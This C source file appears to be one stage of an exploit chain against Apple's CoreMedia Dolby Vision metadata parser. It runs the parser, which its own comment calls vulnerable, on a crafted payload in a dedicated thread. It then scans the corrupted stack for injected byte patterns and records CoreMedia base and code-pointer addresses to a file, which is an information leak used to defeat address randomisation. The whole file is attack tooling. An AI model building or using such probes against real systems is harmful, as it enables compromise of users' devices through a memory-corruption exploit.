// Dolby Vision metadata parser stack probe.
//
// Runs the CoreMedia DM version/level parse on a dedicated pthread with a large stack, so the
// stack writes performed by the vulnerable metadata parser stay on that thread and cannot upset
// the main JavaScript thread. The report (metadata field needles + CoreMedia code pointers) is
// written to a file for the caller to read in a later invocation.

#include <CoreFoundation/CoreFoundation.h>
#include <dlfcn.h>
#include <fcntl.h>
#include <pthread.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>

typedef int (*b27_dmver_fn)(CFDataRef);

typedef struct {
    const uint8_t *payload;
    size_t len;
    size_t window;
    char spec[2048];
    char out_path[512];
    int status;
} b27_dm_args;

static size_t b27_hex_to_bytes(const char *hex, uint8_t *out, size_t cap) {
    size_t count = 0;
    size_t length = strlen(hex);
    for (size_t i = 0; i + 1 < length && count < cap; i += 2) {
        unsigned value = 0;
        if (sscanf(hex + i, "%2x", &value) != 1) {
            break;
        }
        out[count++] = (uint8_t)value;
    }
    return count;
}

static void *b27_dm_thread(void *raw) {
    b27_dm_args *args = (b27_dm_args *)raw;
    args->status = -1;
    void *handle = dlopen("/System/Library/Frameworks/CoreMedia.framework/CoreMedia", RTLD_NOW);
    if (!handle) {
        return NULL;
    }
    b27_dmver_fn function = (b27_dmver_fn)dlsym(handle, "CMGetDMVersionLevelFromRPU");
    if (!function) {
        dlclose(handle);
        return NULL;
    }
    uintptr_t cm_base = 0;
    Dl_info image;
    if (dladdr((void *)function, &image) != 0 && image.dli_fbase) {
        cm_base = (uintptr_t)image.dli_fbase;
    }
    CFDataRef data = CFDataCreate(NULL, args->payload, (CFIndex)args->len);
    if (!data) {
        dlclose(handle);
        return NULL;
    }

    volatile uint8_t marker = 0;
    uintptr_t anchor = (uintptr_t)&marker;
    uintptr_t start = (anchor - args->window) & ~(uintptr_t)15;
    int result = function(data);

    size_t window = args->window;
    uint8_t *snapshot = (uint8_t *)malloc(window);
    if (!snapshot) {
        CFRelease(data);
        dlclose(handle);
        return NULL;
    }
    memcpy(snapshot, (const void *)start, window);

    size_t report_cap = 65536;
    char *report = (char *)malloc(report_cap);
    if (!report) {
        free(snapshot);
        CFRelease(data);
        dlclose(handle);
        return NULL;
    }
    size_t offset = 0;
    offset += snprintf(report + offset, report_cap - offset,
                       "dmver=%d window=0x%zx anchor=0x%lx start=0x%lx cm_base=0x%lx\n",
                       result, window, (unsigned long)anchor, (unsigned long)start,
                       (unsigned long)cm_base);

    // spec: "label:hex,label:hex,..."
    char spec_copy[2048];
    strncpy(spec_copy, args->spec, sizeof(spec_copy) - 1);
    spec_copy[sizeof(spec_copy) - 1] = '\0';
    char *save = NULL;
    for (char *item = strtok_r(spec_copy, ",", &save); item; item = strtok_r(NULL, ",", &save)) {
        char *colon = strchr(item, ':');
        if (!colon) {
            continue;
        }
        *colon = '\0';
        const char *label = item;
        const char *hex = colon + 1;
        uint8_t needle[64];
        size_t needle_len = b27_hex_to_bytes(hex, needle, sizeof(needle));
        if (needle_len == 0) {
            continue;
        }
        size_t hits = 0;
        for (size_t i = 0; i + needle_len <= window; i++) {
            if (snapshot[i] != needle[0]) {
                continue;
            }
            if (memcmp(snapshot + i, needle, needle_len) != 0) {
                continue;
            }
            hits++;
            uintptr_t slot = start + i;
            offset += snprintf(report + offset, report_cap - offset,
                               "HIT %s slot=0x%lx frm=0x%lx\n",
                               label, (unsigned long)slot, (unsigned long)(anchor - slot));
            if (hits >= 40 || offset > report_cap - 512) {
                break;
            }
        }
        offset += snprintf(report + offset, report_cap - offset, "hits %s=%zu\n", label, hits);
        if (offset > report_cap - 512) {
            break;
        }
    }

    if (cm_base != 0) {
        size_t code_pointers = 0;
        for (size_t i = 0; i + 8 <= window; i += 8) {
            uint64_t value = 0;
            memcpy(&value, snapshot + i, sizeof(value));
            if (value >= (uint64_t)cm_base && value < (uint64_t)cm_base + 0x800000ULL) {
                code_pointers++;
                if (code_pointers <= 80) {
                    uintptr_t slot = start + i;
                    offset += snprintf(report + offset, report_cap - offset,
                                       "CMCODE slot=0x%lx frm=0x%lx val=0x%llx\n",
                                       (unsigned long)slot, (unsigned long)(anchor - slot),
                                       (unsigned long long)value);
                }
            }
        }
        offset += snprintf(report + offset, report_cap - offset, "cmcode_count=%zu\n", code_pointers);
    }

    int fd = open(args->out_path, O_WRONLY | O_CREAT | O_TRUNC, 0600);
    if (fd >= 0) {
        ssize_t written = 0;
        size_t total = offset;
        while (written < (ssize_t)total) {
            ssize_t step = write(fd, report + written, total - (size_t)written);
            if (step <= 0) {
                break;
            }
            written += step;
        }
        close(fd);
        args->status = 0;
    }

    free(report);
    free(snapshot);
    CFRelease(data);
    dlclose(handle);
    return NULL;
}

int b27_dmstack_thread(const void *payload, size_t len, size_t window, const char *spec,
                       const char *outPath) {
    b27_dm_args args;
    memset(&args, 0, sizeof(args));
    args.payload = (const uint8_t *)payload;
    args.len = len;
    args.window = window;
    args.status = -1;
    strncpy(args.spec, spec, sizeof(args.spec) - 1);
    strncpy(args.out_path, outPath, sizeof(args.out_path) - 1);

    pthread_attr_t attributes;
    if (pthread_attr_init(&attributes) != 0) {
        return -10;
    }
    pthread_attr_setstacksize(&attributes, 8 * 1024 * 1024);
    pthread_t thread;
    int created = pthread_create(&thread, &attributes, b27_dm_thread, &args);
    pthread_attr_destroy(&attributes);
    if (created != 0) {
        return -11;
    }
    pthread_join(thread, NULL);
    return args.status;
}
